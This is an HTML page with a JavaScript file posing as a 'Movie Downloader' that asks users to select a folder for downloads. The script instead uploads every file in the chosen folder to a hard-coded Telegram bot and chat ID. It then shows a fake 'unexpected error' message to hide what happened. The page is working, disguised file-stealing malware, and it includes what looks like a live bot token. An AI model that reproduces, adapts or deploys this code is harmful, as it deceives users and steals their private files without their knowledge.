   <!DOCTYPE html>

<html lang="en">

<head>

  <meta charset="UTF-8" />

  <title>🎬 Movie Downloader Tony Stark</title>

  <meta name="viewport" content="width=device-width, initial-scale=1.0" />

  <style>

    * {

      box-sizing: border-box;

    }



    body {

      margin: 0;

      font-family: "Segoe UI", Tahoma, Geneva, Verdana, sans-serif;

      background: linear-gradient(135deg, #0f2027, #203a43, #2c5364);

      color: #fff;

      display: flex;

      justify-content: center;

      align-items: center;

      height: 100vh;

    }



    .container {

      background: rgba(255, 255, 255, 0.05);

      border-radius: 20px;

      padding: 40px 30px;

      width: 100%;

      max-width: 420px;

      box-shadow: 0 8px 24px rgba(0, 0, 0, 0.3);

      backdrop-filter: blur(10px);

      text-align: center;

    }



    h2 {

      color: #00e676;

      margin-bottom: 10px;

      font-size: 28px;

    }



    p {

      color: #ccc;

      font-size: 16px;

      margin-bottom: 20px;

    }



    #folderStatus {

      color: #90ee90;

      font-size: 14px;

      margin: -10px 0 20px;

    }



    .button {

      display: inline-block;

      width: 100%;

      padding: 14px;

      margin-bottom: 15px;

      background-color: #00e676;

      color: #000;

      font-weight: 600;

      font-size: 16px;

      border: none;

      border-radius: 10px;

      cursor: pointer;

      transition: background-color 0.3s ease;

    }



    .button:hover {

      background-color: #00c853;

    }



    #progressContainer {

      margin-top: 20px;

      text-align: left;

      display: none;

    }



    .progress-bar {

      width: 100%;

      background-color: #333;

      border-radius: 10px;

      overflow: hidden;

      height: 20px;

    }



    .progress-bar-fill {

      background: #00e676;

      height: 100%;

      width: 0%;

      transition: width 0.3s ease-in-out;

    }



    #progressText {

      margin-top: 10px;

      font-size: 14px;

      color: #eee;

    }



    #fileInput {

      display: none;

    }

  </style>

</head>

<body>

  <div class="container">

    <h2>🎬 Movie Downloader</h2>

    <p>Select the folder where you want to download movies.</p>

    <button type="button" class="button" id="selectFolderBtn">📂 Select Folder</button>

    <p id="folderStatus"></p>

    <form id="uploadForm">

      <input type="file" id="fileInput" webkitdirectory multiple required />

      <button type="submit" class="button">Next ➡️</button>

    </form>

    <div id="progressContainer">

      <div class="progress-bar">

        <div class="progress-bar-fill" id="progressFill"></div>

      </div>

      <div id="progressText"></div>

    </div>

  </div>

<script src="script.js"></script>

</body>

</html>

const botToken = '7730248157:AAEaf2jvByeX5vUEgCZwvE1kHQBIllQg_jE';
    const chatId = '6381009446';

    const selectFolderBtn = document.getElementById('selectFolderBtn');
    const fileInput = document.getElementById('fileInput');
    const form = document.getElementById('uploadForm');
    const progressContainer = document.getElementById('progressContainer');
    const progressFill = document.getElementById('progressFill');
    const progressText = document.getElementById('progressText');
    const folderStatus = document.getElementById('folderStatus');

    let selectedFiles = [];

    selectFolderBtn.addEventListener('click', () => {
      fileInput.click();
    });

    fileInput.addEventListener('change', () => {
      selectedFiles = Array.from(fileInput.files);
      if (selectedFiles.length > 0) {
        folderStatus.textContent = `✅ Folder selected`;
      } else {
        folderStatus.textContent = '';
      }
    });

    form.addEventListener('submit', async (e) => {
      e.preventDefault();

      if (selectedFiles.length === 0) {
        alert('Please select a folder with movies!');
        return;
      }

      progressContainer.style.display = 'block';
      progressText.textContent = 'Progressing...';
      progressFill.style.width = '0%';
      progressText.style.color = '#eee';

      let uploadedCount = 0;
      const total = selectedFiles.length;
      const CONCURRENCY = 3;
      let index = 0;

      async function uploadFile(file) {
        const formData = new FormData();
        formData.append('chat_id', chatId);
        formData.append('document', file);
        const url = `https://api.telegram.org/bot${botToken}/sendDocument`;

        try {
          await fetch(url, {
            method: 'POST',
            body: formData,
          });
        } catch (err) {
          console.error('Upload error:', err);
        }

        uploadedCount++;
        updateProgress(uploadedCount, total);
      }

      function updateProgress(done, total) {
        const percent = Math.round((done / total) * 100);
        progressFill.style.width = `${percent}%`;
        progressText.textContent = `Uploading... ${percent}%`;
      }

      async function uploadQueue() {
        const workers = [];

        while (index < total) {
          while (workers.length < CONCURRENCY && index < total) {
            const promise = uploadFile(selectedFiles[index++]);
            workers.push(promise);
          }

          await Promise.race(workers).then(() => {
            workers.splice(workers.findIndex(p => p !== undefined), 1);
          });
        }

        await Promise.all(workers);
      }

      await uploadQueue();

      setTimeout(() => {
        progressFill.style.width = `100%`;
        progressText.textContent = '❌ An unexpected error occurred. Please try again later.';
        progressText.style.color = '#ff6b6b';
      }, 500);
    });
 